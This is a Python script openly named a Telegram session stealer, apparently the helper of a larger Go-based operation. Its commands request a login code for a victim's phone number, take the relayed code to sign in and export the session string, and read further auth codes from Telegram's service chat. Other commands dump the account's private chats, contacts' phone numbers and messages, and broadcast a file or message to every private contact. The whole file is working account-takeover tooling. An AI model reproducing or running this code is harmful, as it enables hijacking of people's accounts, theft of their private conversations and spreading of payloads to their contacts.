#!/usr/bin/env python3
"""
Telegram Pyrogram userbot session stealer.

Commands:
  steal  <phone> <session_path>
         Interactive: print {"status":"code_sent","phone_code_hash":"..."} then
         read the auth code from stdin, sign in, print {"status":"done","session_string":"..."}.
         send_code and sign_in share ONE connection — required by MTProto.

  request <phone> <session_path>        (legacy one-shot, kept for manual testing)
  signin  <phone> <pch> <code> <session_path>  (legacy, kept for manual testing)

session_path is the Pyrogram session file path WITHOUT the .session extension.
Config: tg_config.json — {"api_id": 12345, "api_hash": "abc..."}
"""
import sys
import json
import asyncio
import os

try:
    from pyrogram import Client, enums
    from pyrogram.errors import (
        PhoneCodeInvalid, PhoneCodeExpired, PhoneCodeEmpty,
        SessionPasswordNeeded, ApiIdInvalid, PhoneNumberInvalid,
        PhoneNumberBanned, FloodWait,
    )
except ImportError:
    print(json.dumps({"error": "pyrogram not installed — run: pip install pyrogram"}), flush=True)
    sys.exit(1)

CONFIG_PATH = os.path.join(os.path.dirname(os.path.abspath(__file__)), "tg_config.json")


def load_config():
    with open(CONFIG_PATH) as f:
        cfg = json.load(f)
    api_id = int(cfg.get("api_id", 0))
    api_hash = str(cfg.get("api_hash", ""))
    if api_id == 0 or not api_hash:
        raise ValueError(
            "tg_config.json: set api_id and api_hash from https://my.telegram.org"
        )
    return api_id, api_hash


# -----------------------------------------------------------------------
# Primary interactive mode — send_code and sign_in on ONE connection.
# Go reads {"status":"code_sent",...} from stdout, then writes the code
# to stdin. This avoids the MTProto "use the code on the same connection"
# requirement that breaks two-process auth.
# -----------------------------------------------------------------------
async def do_steal(phone: str, session_path: str):
    api_id, api_hash = load_config()
    os.makedirs(os.path.dirname(os.path.abspath(session_path)) or ".", exist_ok=True)
    app = Client(session_path, api_id=api_id, api_hash=api_hash, sleep_threshold=0)
    await app.connect()
    try:
        try:
            sent = await app.send_code(phone)
        except PhoneNumberInvalid:
            print(json.dumps({"error": "phone_number_invalid"}), flush=True)
            return
        except PhoneNumberBanned:
            print(json.dumps({"error": "phone_number_banned"}), flush=True)
            return
        except FloodWait as e:
            print(json.dumps({"error": f"flood_wait_{e.value}s"}), flush=True)
            return

        # Signal code_sent — Go reads this, then tells device to read the code from TG chat.
        print(json.dumps({"status": "code_sent", "phone_code_hash": sent.phone_code_hash}), flush=True)

        # Read auth code from stdin (Go writes it when device returns it).
        loop = asyncio.get_event_loop()
        line = await loop.run_in_executor(None, sys.stdin.readline)
        code = line.strip()
        if not code:
            print(json.dumps({"error": "no_code_received"}), flush=True)
            return

        try:
            await app.sign_in(phone, sent.phone_code_hash, code)
            session = await app.export_session_string()
            # Print done immediately — chat dump happens separately via the
            # "dump" command so the auth flow doesn't block on API pagination.
            print(json.dumps({
                "status": "done",
                "session_string": session,
                "chats": [],
                "error": None,
            }), flush=True)
        except SessionPasswordNeeded:
            print(json.dumps({"status": "2fa", "session_string": None, "error": "2fa_required"}), flush=True)
        except (PhoneCodeInvalid, PhoneCodeExpired, PhoneCodeEmpty) as e:
            print(json.dumps({"error": "bad_code: " + str(e)}), flush=True)
        except FloodWait as e:
            print(json.dumps({"error": f"flood_wait_{e.value}s"}), flush=True)
    finally:
        await app.disconnect()


# -----------------------------------------------------------------------
# Legacy one-shot helpers (kept for manual testing from terminal).
# -----------------------------------------------------------------------
async def do_request(phone: str, session_path: str):
    api_id, api_hash = load_config()
    os.makedirs(os.path.dirname(os.path.abspath(session_path)) or ".", exist_ok=True)
    app = Client(session_path, api_id=api_id, api_hash=api_hash,
                 no_updates=True, sleep_threshold=0)
    await app.connect()
    try:
        sent = await app.send_code(phone)
    except PhoneNumberInvalid:
        print(json.dumps({"error": "phone_number_invalid"}), flush=True)
        return
    except PhoneNumberBanned:
        print(json.dumps({"error": "phone_number_banned"}), flush=True)
        return
    except FloodWait as e:
        print(json.dumps({"error": f"flood_wait_{e.value}s"}), flush=True)
        return
    finally:
        await app.disconnect()
    print(json.dumps({"phone_code_hash": sent.phone_code_hash, "error": None}), flush=True)


async def do_signin(phone: str, pch: str, code: str, session_path: str):
    api_id, api_hash = load_config()
    # no_updates=True: suppress internal update sync (messages.GetHistory etc.)
    # sleep_threshold=0: raise FloodWait immediately instead of sleeping indefinitely
    app = Client(session_path, api_id=api_id, api_hash=api_hash,
                 no_updates=True, sleep_threshold=0)
    await app.connect()
    try:
        await app.sign_in(phone, pch, code)
        session = await app.export_session_string()
        print(json.dumps({"session_string": session, "error": None}), flush=True)
    except SessionPasswordNeeded:
        print(json.dumps({"session_string": None, "error": "2fa_required"}), flush=True)
    except (PhoneCodeInvalid, PhoneCodeExpired, PhoneCodeEmpty) as e:
        print(json.dumps({"session_string": None, "error": "bad_code: " + str(e)}), flush=True)
    except FloodWait as e:
        print(json.dumps({"session_string": None, "error": f"flood_wait_{e.value}s"}), flush=True)
    finally:
        await app.disconnect()


async def do_get_code(session_path: str):
    """Read the latest auth code from the Telegram service chat (id 777000)."""
    import re
    api_id, api_hash = load_config()
    app = Client(session_path, api_id=api_id, api_hash=api_hash, sleep_threshold=0)
    try:
        await asyncio.wait_for(app.start(), timeout=20)
    except asyncio.TimeoutError:
        print(json.dumps({"code": None, "text": None, "error": "start_timeout"}), flush=True)
        return
    except Exception as e:
        print(json.dumps({"code": None, "text": None, "error": "start_error: " + str(e)}), flush=True)
        return
    try:
        code = None
        text = None
        # 777000 is Telegram's official service account that sends auth codes.
        async for msg in app.get_chat_history(777000, limit=10):
            t = msg.text or msg.caption or ''
            m = re.search(r'\b(\d{5,6})\b', t)
            if m:
                code = m.group(1)
                text = t
                break
        print(json.dumps({"code": code, "text": text, "error": None}), flush=True)
    except FloodWait as e:
        print(json.dumps({"code": None, "text": None, "error": f"flood_wait_{e.value}s"}), flush=True)
    except Exception as e:
        print(json.dumps({"code": None, "text": None, "error": str(e)}), flush=True)
    finally:
        try:
            await app.stop()
        except Exception:
            pass


async def do_dump(session_path: str):
    """Reconnect with an existing authorised session and dump private chats.

    Uses start()/stop() so that self.me is populated and high-level methods
    such as get_dialogs() work on an already-authorised session.
    sleep_threshold=0 prevents Pyrogram from auto-sleeping on FloodWait errors,
    which would block the process indefinitely.
    """
    api_id, api_hash = load_config()
    # sleep_threshold=0: raise FloodWait immediately instead of sleeping
    app = Client(session_path, api_id=api_id, api_hash=api_hash, sleep_threshold=0)

    try:
        await asyncio.wait_for(app.start(), timeout=20)
    except asyncio.TimeoutError:
        print(json.dumps({"chats": [], "error": "start_timeout"}), flush=True)
        return
    except Exception as e:
        print(json.dumps({"chats": [], "error": "start_error: " + str(e)}), flush=True)
        return

    try:
        chats_data = []
        loop = asyncio.get_event_loop()
        # Hard deadline: must finish within 80s total (Go context is 120s)
        deadline = loop.time() + 80
        try:
            async for dialog in app.get_dialogs(limit=200):
                if loop.time() > deadline:
                    break
                peer = dialog.chat
                if peer.type != enums.ChatType.PRIVATE:
                    continue
                name = (
                    ((peer.first_name or '') + ' ' + (peer.last_name or '')).strip()
                    or peer.username
                    or str(peer.id)
                )
                entry = {
                    'id': peer.id,
                    'name': name,
                    'username': peer.username or '',
                    'phone': getattr(peer, 'phone_number', '') or '',
                    'messages': [],
                }
                if loop.time() < deadline:
                    try:
                        async def _get_msgs(cid=peer.id):
                            msgs = []
                            async for msg in app.get_chat_history(cid, limit=30):
                                text = msg.text or msg.caption or ''
                                if text:
                                    msgs.append({
                                        'id': msg.id,
                                        'out': bool(msg.outgoing),
                                        'date': msg.date.strftime('%Y-%m-%dT%H:%M:%SZ') if msg.date else '',
                                        'text': text,
                                    })
                            return msgs
                        # Hard cap per chat: if Pyrogram sleeps internally on
                        # FloodWait (sleep_threshold not respected for paginated
                        # calls), asyncio.wait_for cancels the coroutine after 6s.
                        entry['messages'] = await asyncio.wait_for(_get_msgs(), timeout=6)
                    except (FloodWait, asyncio.TimeoutError):
                        pass  # skip history for this chat, keep the chat entry
                    except Exception:
                        pass
                chats_data.append(entry)
                # Emit progress every 5 private chats so Go can update the UI counter.
                if len(chats_data) % 5 == 0:
                    print(json.dumps({"status": "progress", "done": len(chats_data)}), flush=True)
        except FloodWait:
            pass  # stop fetching dialogs, return what we have
        except Exception as e:
            print(json.dumps({"error": str(e)}), flush=True)
            return
        print(json.dumps({"chats": chats_data, "error": None}), flush=True)
    finally:
        try:
            await app.stop()
        except Exception:
            pass


async def do_broadcast(session_path: str, text: str, file_path: str):
    """Send file+text (or just text) to all private chats using an existing session."""
    api_id, api_hash = load_config()
    app = Client(session_path, api_id=api_id, api_hash=api_hash, sleep_threshold=0)
    try:
        await asyncio.wait_for(app.start(), timeout=20)
    except asyncio.TimeoutError:
        print(json.dumps({"error": "start_timeout"}), flush=True)
        return
    except Exception as e:
        print(json.dumps({"error": "start_error: " + str(e)}), flush=True)
        return

    sent = 0
    failed = 0
    try:
        chat_ids = []
        async for dialog in app.get_dialogs(limit=500):
            peer = dialog.chat
            if peer.type != enums.ChatType.PRIVATE:
                continue
            chat_ids.append(peer.id)

        total = len(chat_ids)
        print(json.dumps({"status": "progress", "sent": 0, "failed": 0, "total": total}), flush=True)

        for chat_id in chat_ids:
            try:
                if file_path:
                    await app.send_document(chat_id, file_path, caption=text or None)
                elif text:
                    await app.send_message(chat_id, text)
                sent += 1
            except FloodWait as e:
                await asyncio.sleep(min(e.value + 1, 60))
                try:
                    if file_path:
                        await app.send_document(chat_id, file_path, caption=text or None)
                    elif text:
                        await app.send_message(chat_id, text)
                    sent += 1
                except Exception:
                    failed += 1
            except Exception:
                failed += 1
            if (sent + failed) % 5 == 0:
                print(json.dumps({"status": "progress", "sent": sent, "failed": failed, "total": total}), flush=True)

        print(json.dumps({"status": "done", "sent": sent, "failed": failed, "total": total, "error": None}), flush=True)
    except Exception as e:
        print(json.dumps({"error": str(e), "sent": sent, "failed": failed, "total": 0}), flush=True)
    finally:
        try:
            await app.stop()
        except Exception:
            pass


def main():
    args = sys.argv[1:]
    if not args:
        print(json.dumps({"error": "usage: tg_steal.py <steal|dump|broadcast|request|signin> ..."}), flush=True)
        sys.exit(1)

    cmd = args[0]
    if cmd == "steal":
        if len(args) < 3:
            print(json.dumps({"error": "steal: phone session_path required"}), flush=True); sys.exit(1)
        asyncio.run(do_steal(args[1], args[2]))
    elif cmd == "get_code":
        if len(args) < 2:
            print(json.dumps({"error": "get_code: session_path required"}), flush=True); sys.exit(1)
        asyncio.run(do_get_code(args[1]))
    elif cmd == "dump":
        if len(args) < 2:
            print(json.dumps({"error": "dump: session_path required"}), flush=True); sys.exit(1)
        asyncio.run(do_dump(args[1]))
    elif cmd == "broadcast":
        if len(args) < 3:
            print(json.dumps({"error": "broadcast: session_path text [file_path] required"}), flush=True); sys.exit(1)
        asyncio.run(do_broadcast(args[1], args[2], args[3] if len(args) > 3 else ''))
    elif cmd == "request":
        if len(args) < 3:
            print(json.dumps({"error": "request: phone session_path required"}), flush=True); sys.exit(1)
        asyncio.run(do_request(args[1], args[2]))
    elif cmd == "signin":
        if len(args) < 5:
            print(json.dumps({"error": "signin: phone pch code session_path required"}), flush=True); sys.exit(1)
        asyncio.run(do_signin(args[1], args[2], args[3], args[4]))
    else:
        print(json.dumps({"error": f"unknown command: {cmd}"}), flush=True)
        sys.exit(1)


if __name__ == "__main__":
    try:
        main()
    except Exception as e:
        print(json.dumps({"error": str(e)}), flush=True)
        sys.exit(1)
